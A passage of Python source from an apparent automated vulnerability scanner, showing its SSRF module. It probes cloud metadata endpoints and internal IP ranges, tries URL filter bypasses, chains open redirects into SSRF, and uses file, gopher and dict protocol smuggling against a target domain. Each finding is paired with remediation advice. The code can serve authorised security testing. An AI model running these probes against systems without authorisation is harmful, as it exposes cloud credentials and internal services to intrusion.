    "folder", "dir", "load", "fetch", "proxy", "callback", "api",
    "endpoint", "image", "img", "avatar", "icon", "logo", "preview",
    "site", "html", "val", "validate", "domain", "host", "open", "nav",
    "navigation", "website", "web", "data", "reference", "content",
]


async def _ssrf_specialist(domain: str, endpoints: list, params: list, forms: list) -> dict:
    """Deep SSRF specialist -- extended cloud metadata, IP bypasses, protocol smuggling."""
    results = {"findings": [], "tested": 0, "bypasses_tested": 0}
    sem = asyncio.Semaphore(MAX_CONCURRENT)
    base_url = f"https://{domain}"

    async with httpx.AsyncClient(verify=False, follow_redirects=True, timeout=REQUEST_TIMEOUT) as client:

        # Find SSRF-candidate parameters
        ssrf_candidates = []
        for p in params:
            pname = p.get("param", p.get("name", "")).lower()
            if pname in SSRF_PARAM_NAMES:
                ssrf_candidates.append(p)

        # Phase 1: Extended cloud metadata -- all providers
        for candidate in ssrf_candidates[:20]:
            url = candidate.get("url", "")
            param = candidate.get("param", candidate.get("name", ""))
            if not url or not param:
                continue

            for cloud_name, cloud_info in CLOUD_METADATA_EXTENDED.items():
                for meta_url in cloud_info["urls"]:
                    async with sem:
                        try:
                            test_url = f"{url}?{param}={urllib.parse.quote(meta_url)}"
                            resp = await client.get(test_url, timeout=10)
                            results["tested"] += 1
                            body = resp.content.decode("utf-8", errors="replace")

                            for indicator in cloud_info["detect"]:
                                if indicator.lower() in body.lower():
                                    results["findings"].append({
                                        "type": f"SSRF to {cloud_name.upper()} Cloud Metadata",
                                        "severity": "critical",
                                        "location": test_url,
                                        "evidence": (
                                            f"Server fetched {cloud_name.upper()} metadata: {meta_url}. "
                                            f"Found indicator: '{indicator}'. Full cloud compromise possible."
                                        ),
                                        "payload": meta_url,
                                        "remediation": "Block requests to metadata IPs. Implement URL allowlisting.",
                                        "confidence": 95,
                                    })
                                    break
                        except Exception:
                            pass

        # Phase 2: Internal IP range scanning
        for candidate in ssrf_candidates[:15]:
            url = candidate.get("url", "")
            param = candidate.get("param", candidate.get("name", ""))
            if not url or not param:
                continue

            # Get baseline
            try:
                baseline_resp = await client.get(f"{url}?{param}=https://example.com", timeout=10)
                baseline_size = len(baseline_resp.content.decode("utf-8", errors="replace"))
                results["tested"] += 1
            except Exception:
                baseline_size = 0

            for internal_url in INTERNAL_IP_RANGES[:15]:
                async with sem:
                    try:
                        test_url = f"{url}?{param}={urllib.parse.quote(internal_url)}"
                        resp = await client.get(test_url, timeout=10)
                        results["tested"] += 1
                        body = resp.content.decode("utf-8", errors="replace")
                        body_lower = body.lower()

                        # Check for service indicators
                        service_indicators = {
                            "redis": ["redis_version", "+OK", "-ERR"],
                            "elasticsearch": ["cluster_name", "cluster_uuid", "lucene_version"],
                            "mongodb": ["mongodb", "errmsg", "ismaster"],
                            "nginx": ["nginx", "welcome to nginx"],
                            "apache": ["apache", "it works"],
                            "mysql": ["mysql", "mariadb"],
                            "postgresql": ["postgresql", "psql"],
                            "consul": ["consul", "datacenter"],
                            "docker": ["docker", "containers"],
                        }

                        for svc, indicators in service_indicators.items():
                            for ind in indicators:
                                if ind.lower() in body_lower:
                                    results["findings"].append({
                                        "type": "SSRF to Internal Service",
                                        "severity": "high",
                                        "location": test_url,
                                        "evidence": (
                                            f"Server fetched internal URL {internal_url}. "
                                            f"Service '{svc}' detected (indicator: '{ind}'). "
                                            f"Attacker can scan internal network."
                                        ),
                                        "payload": internal_url,
                                        "remediation": "Block requests to internal IPs. Use URL allowlisting.",
                                        "confidence": 85,
                                    })
                                    break

                        # Check for size difference (blind SSRF indicator)
                        size_diff = abs(len(body) - baseline_size)
                        if size_diff > 500 and len(body) > baseline_size and resp.status_code == 200:
                            results["findings"].append({
                                "type": "Potential Blind SSRF",
                                "severity": "medium",
                                "location": test_url,
                                "evidence": (
                                    f"Response differs significantly when pointing to {internal_url} "
                                    f"({len(body)}B vs {baseline_size}B baseline). "
                                    f"May indicate internal service access."
                                ),
                                "payload": internal_url,
                                "remediation": "Investigate and block internal IP access.",
                                "confidence": 60,
                            })

                    except Exception:
                        pass

        # Phase 3: URL bypass techniques
        for candidate in ssrf_candidates[:10]:
            url = candidate.get("url", "")
            param = candidate.get("param", candidate.get("name", ""))
            if not url or not param:
                continue

            for bypass_url, bypass_type in URL_BYPASS_TECHNIQUES:
                async with sem:
                    try:
                        test_url = f"{url}?{param}={urllib.parse.quote(bypass_url)}"
                        resp = await client.get(test_url, timeout=10)
                        results["tested"] += 1
                        results["bypasses_tested"] += 1
                        body = resp.content.decode("utf-8", errors="replace").lower()

                        # Check if bypass reached internal content
                        internal_indicators = [
                            "root:", "[extensions]", "localhost", "internal",
                            "redis_version", "cluster_name", "instance-id",
                        ]
                        for ind in internal_indicators:
                            if ind in body:
                                results["findings"].append({
                                    "type": f"SSRF Filter Bypass ({bypass_type})",
                                    "severity": "critical",
                                    "location": test_url,
                                    "evidence": (
                                        f"SSRF filter bypassed using {bypass_type} technique. "
                                        f"URL: {bypass_url}. Found: '{ind}'. "
                                        f"Internal network accessible despite filtering."
                                    ),
                                    "payload": bypass_url,
                                    "remediation": "Use allowlist-based URL validation. Parse and validate the resolved IP address, not the URL string.",
                                    "confidence": 90,
                                })
                                break
                    except Exception:
                        pass

        # Phase 4: Redirect chain SSRF (open redirect + SSRF combo)
        # Find open redirect endpoints first
        redirect_params = ["url", "redirect", "next", "return", "goto", "dest", "target"]
        open_redirect_endpoints = []

        for ep in endpoints[:30]:
            parsed = urllib.parse.urlparse(ep)
            if parsed.query:
                for qp in urllib.parse.parse_qs(parsed.query):
                    if qp.lower() in redirect_params:
                        open_redirect_endpoints.append((ep, qp))

        for p in params:
            pname = p.get("param", p.get("name", "")).lower()
            if pname in redirect_params:
                open_redirect_endpoints.append((p.get("url", ""), pname))

        # Chain: open redirect -> SSRF to cloud metadata
        for redir_url, redir_param in open_redirect_endpoints[:5]:
            if not redir_url:
                continue
            for cloud_name, cloud_info in list(CLOUD_METADATA_EXTENDED.items())[:3]:
                meta_url = cloud_info["urls"][0]
                async with sem:
                    try:
                        # Build redirect chain
                        chain_url = f"{redir_url}?{redir_param}={urllib.parse.quote(meta_url)}"
                        # Now use chain_url as SSRF payload
                        for candidate in ssrf_candidates[:5]:
                            curl = candidate.get("url", "")
                            cparam = candidate.get("param", candidate.get("name", ""))
                            if not curl or not cparam:
                                continue

                            test_url = f"{curl}?{cparam}={urllib.parse.quote(chain_url)}"
                            resp = await client.get(test_url, timeout=15)
                            results["tested"] += 1
                            body = resp.content.decode("utf-8", errors="replace")

                            for indicator in cloud_info["detect"]:
                                if indicator.lower() in body.lower():
                                    results["findings"].append({
                                        "type": f"SSRF via Redirect Chain ({cloud_name.upper()})",
                                        "severity": "critical",
                                        "location": test_url,
                                        "evidence": (
                                            f"Chained open redirect + SSRF to reach {cloud_name.upper()} metadata. "
                                            f"Redirect: {redir_url}?{redir_param}={meta_url}. "
                                            f"Found: '{indicator}'."
                                        ),
                                        "payload": chain_url,
                                        "remediation": "Fix open redirect AND SSRF. Validate final resolved URL.",
                                        "confidence": 90,
                                    })
                                    break
                    except Exception:
                        pass

        # Phase 5: Protocol smuggling
        for candidate in ssrf_candidates[:10]:
            url = candidate.get("url", "")
            param = candidate.get("param", candidate.get("name", ""))
            if not url or not param:
                continue

            for smuggle_url, smuggle_type in PROTOCOL_SMUGGLING:
                async with sem:
                    try:
                        test_url = f"{url}?{param}={urllib.parse.quote(smuggle_url)}"
                        resp = await client.get(test_url, timeout=10)
                        results["tested"] += 1
                        body = resp.content.decode("utf-8", errors="replace").lower()

                        # Check for file:// content
                        if smuggle_type.startswith("file_"):
                            file_indicators = ["root:", "[extensions]", "localhost", "/bin/",
                                             "windows", "system32", "PATH=", "HOME="]
                            for ind in file_indicators:
                                if ind.lower() in body:
                                    results["findings"].append({
                                        "type": f"SSRF Protocol Smuggling ({smuggle_type})",
                                        "severity": "critical",
                                        "location": test_url,
                                        "evidence": (
                                            f"Protocol smuggling via {smuggle_url} succeeded. "
                                            f"Found: '{ind}'. Local file system accessible."
                                        ),
                                        "payload": smuggle_url,
                                        "remediation": "Block non-HTTP protocols. Whitelist allowed URL schemes.",
                                        "confidence": 90,
                                    })
                                    break

                        # Check for gopher/dict results
                        elif "gopher" in smuggle_type or "dict" in smuggle_type:
                            svc_indicators = ["redis_version", "+ok", "-err", "stat ",
                                            "version", "uptime", "connected_clients"]
                            for ind in svc_indicators:
                                if ind in body:
                                    results["findings"].append({
                                        "type": f"SSRF Protocol Smuggling ({smuggle_type})",
                                        "severity": "critical",
                                        "location": test_url,
                                        "evidence": (
                                            f"Gopher/Dict protocol smuggling to internal service. "
                                            f"URL: {smuggle_url}. Found: '{ind}'."
                                        ),
                                        "payload": smuggle_url,
                                        "remediation": "Block gopher:// and dict:// protocols. Use URL scheme allowlist.",
                                        "confidence": 85,
                                    })
                                    break
                    except Exception:
                        pass

    return results


# ═══════════════════════════════════════════════════════════════
# MAIN ENTRY POINT
# ═══════════════════════════════════════════════════════════════

SPECIALISTS = {
    "idor": _idor_specialist,
    "xss": _xss_specialist,
    "ssrf": _ssrf_specialist,
}


async def run_specialist(domain: str, mode: str, endpoints: list = None,
                         params: list = None, forms: list = None) -> dict:
    """
    Run a specialist deep-dive scan.

    Args:
        domain: Target domain
        mode: "idor", "xss", or "ssrf"
        endpoints: List of discovered endpoint URLs
        params: List of parameter dicts with {url, param, value}
        forms: List of form dicts with {action, method, inputs}

    Returns:
        dict with findings, tested count, and specialist-specific metadata
    """
    endpoints = endpoints or []
    params = params or []
    forms = forms or []

    if mode not in SPECIALISTS:
        return {"error": f"Unknown specialist mode: {mode}. Choose: {', '.join(SPECIALISTS.keys())}"}

    specialist_fn = SPECIALISTS[mode]

    print(f"  [SPECIALIST] Running {mode.upper()} deep-dive on {domain}...", flush=True)
    print(f"    Endpoints: {len(endpoints)}, Params: {len(params)}, Forms: {len(forms)}", flush=True)

    result = await specialist_fn(domain, endpoints, params, forms)

    print(f"  [SPECIALIST] {mode.upper()} complete: {len(result.get('findings', []))} findings, {result.get('tested', 0)} tests", flush=True)

    return result
